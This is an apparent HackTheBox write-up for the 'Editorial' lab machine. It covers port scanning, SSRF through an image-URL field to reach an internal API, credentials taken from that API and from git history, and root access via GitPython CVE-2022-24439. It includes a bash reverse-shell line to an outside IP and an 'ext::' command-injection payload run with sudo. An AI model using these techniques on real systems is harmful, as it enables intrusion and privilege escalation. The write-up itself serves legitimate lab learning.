---
title: "Editorial HackTheBox Writeup: SSRF, Git History and GitPython Abuse"
description: >-
  Editorial HackTheBox Easy Linux machine writeup covering SSRF, Git Log, Git
  Python, with practical enumeration, exploitation, foothold, and privilege
  escalation notes.
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
  anchors:
    visible: true
tags:
  - ctf-writeup
  - hackthebox
  - hackthebox-machine
  - linux
  - easy
  - editorial
  - ssrf
  - git-log
  - git-python
  - penetration-testing
  - privilege-escalation
---

# Editorial

{% embed url="https://app.hackthebox.com/machines/Editorial" %}

{% hint style="warning" %}
**Skills:**

* SSRF
* Git Log
* Git Python
{% endhint %}

## Reconnaissance <a href="#reconnaissance" id="reconnaissance"></a>

**Workspace Setup:**

Set up the workspace by creating three folders to store important content, exploits, and Nmap reconnaissance results.

<figure><img src="../../.gitbook/assets/image (2227).png" alt=""><figcaption></figcaption></figure>

**VPN Connectivity Check**

Check VPN connectivity to ensure stable communication with the target machine.

<figure><img src="../../.gitbook/assets/image (1478).png" alt=""><figcaption></figcaption></figure>

**Open Port Discovery with Nmap:**

Enumerate open ports and export the results to the "allPorts" file in the Nmap directory:

```bash
nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 10.10.11.20 -oG allPorts
```

<figure><img src="../../.gitbook/assets/image (1479).png" alt=""><figcaption></figcaption></figure>

**Open Port Analysis with extractPorts:**

Use the extractPorts function to display open ports in a concise format and copy them to the clipboard.

<figure><img src="../../.gitbook/assets/image (1480).png" alt="" width="563"><figcaption></figcaption></figure>

**Port Version Scan with Nmap:**

Use Nmap to scan service versions and save the output in the "targeted" file:

```bash
nmap -sCV -p80,22 10.10.11.20 -oN targeted
```

<figure><img src="../../.gitbook/assets/image (1481).png" alt=""><figcaption></figcaption></figure>

To resolve domain names into IP addresses via DNS, insert the domain name associated with its IP address into the `/etc/hosts` file.

<figure><img src="../../.gitbook/assets/image (1482).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{5A3E0C8C-D1A1-4B9E-87F0-BFC9F3511BE6}.png" alt=""><figcaption></figcaption></figure>

## Vulnerability [SSRF](/broken/pages/06ZUagVwd35kOATwjJO4):

The "Browse" button allows us to download a file that is supposed to be an image representing the cover of a book. While the “Cover URL linked to your book” text field allows you to enter a URL so that it can be viewed by the service and an image can be uploaded.

<figure><img src="../../.gitbook/assets/image (2232).png" alt=""><figcaption></figcaption></figure>

#### **Opening** [**Burp Suite**](/broken/pages/Fqck7p1EnfZodtbh0fEE)**:**

When an image is uploaded to the server, a link to its storage location is provided.

<figure><img src="../../.gitbook/assets/image (2233).png" alt=""><figcaption></figcaption></figure>

We then perform a brute force attack on all 65,535 ports and see that only port 5000 returns a different response.

<figure><img src="../../.gitbook/assets/image (2234).png" alt=""><figcaption></figcaption></figure>

By checking the contents of internal port 5000, we discover that it allows downloading a file.

<figure><img src="../../.gitbook/assets/image (2235).png" alt=""><figcaption></figcaption></figure>

This file, in JSON format, lists internal APIs with their associated routes. Among them, the `message/authors` route seems particularly critical.

<figure><img src="../../.gitbook/assets/image (2238).png" alt=""><figcaption></figcaption></figure>

With Burp Suite, we therefore access the file via port 5000 at the following address:

```url
http://127.0.0.1:5000/api/latest/metadata/messages/authors
```

<div data-full-width="true"><figure><img src="../../.gitbook/assets/image (2240).png" alt=""><figcaption></figcaption></figure></div>

<figure><img src="../../.gitbook/assets/image (2241).png" alt=""><figcaption></figcaption></figure>

In this file we also find a clear user and password `dev:dev080217_devAPI!@`

<figure><img src="../../.gitbook/assets/image (2242).png" alt=""><figcaption></figcaption></figure>

We then try to connect to `SSH` via port 22, which is open, and succeed in obtaining the user flag.

<figure><img src="../../.gitbook/assets/image (2239).png" alt=""><figcaption></figcaption></figure>

## Privilege Escalation

#### After accessing the Linux server, it is recommended to run the following commands in the terminal to optimize working efficiency and comfort:

```bash
script /dev/null -c bash
# Ctrl+Z

stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```

By navigating to the root of the system, we see the presence of two users: **dev** and **prod**.

<figure><img src="../../.gitbook/assets/image (1465).png" alt="" width="543"><figcaption></figcaption></figure>

The user **dev** has two visible folders and one hidden folder named "git". By running the `git log` command, we observe two distinct commits.

<figure><img src="../../.gitbook/assets/image (1464).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/image (1466).png" alt=""><figcaption></figcaption></figure>

Among these commits, the password of the user **prod** appears in plain text: `prod:080217_Producti0n_2023!@`.

<figure><img src="../../.gitbook/assets/image (1467).png" alt=""><figcaption></figcaption></figure>

We then log in via SSH as user **prod**.

<figure><img src="../../.gitbook/assets/image (1468).png" alt=""><figcaption></figcaption></figure>

### Sudoers:

By running the `sudo -l` command, we discover that we have the ability to run a script as **root**.

<figure><img src="../../.gitbook/assets/image (1470).png" alt=""><figcaption></figcaption></figure>

A vulnerable version of the Git library, identified by the `clone_from` function, is present. By displaying the list of Python packages with `pip3 list`, we notice that **GitPython 3.1.29** is installed, a version known for the vulnerability **CVE-2022-24439**, which allows the execution of arbitrary code. This flaw can be exploited as follows:

<figure><img src="../../.gitbook/assets/image (1471).png" alt=""><figcaption></figcaption></figure>

{% embed url="https://github.com/gitpython-developers/GitPython/issues/1515" %}

We will create an exploit script in the temporary directory to obtain a reverse shell:

```bash
bash -i >& /dev/tcp/10.10.14.139/4444 0>&1
```

<div data-full-width="true"><figure><img src="../../.gitbook/assets/image (1475).png" alt=""><figcaption></figcaption></figure></div>

Then on our machine we listen on port 4444 using **netcat**

<figure><img src="../../.gitbook/assets/image (1474).png" alt="" width="502"><figcaption></figcaption></figure>

Finally, we run the binary with **sudo**, adding our payload:

```
ext::sh -c bash% /tmp/shell
```

{% code overflow="wrap" fullWidth="true" %}
```bash
sudo /usr/bin/python3 /opt/internal_apps/clone_changes/clone_prod_change.py 'ext::sh -c bash% /tmp/shell'
```
{% endcode %}

### Flag root : )

<div align="right"><figure><img src="../../.gitbook/assets/image (1476).png" alt=""><figcaption></figcaption></figure></div>

<figure><img src="../../.gitbook/assets/image (1416).png" alt="" width="563"><figcaption></figcaption></figure>
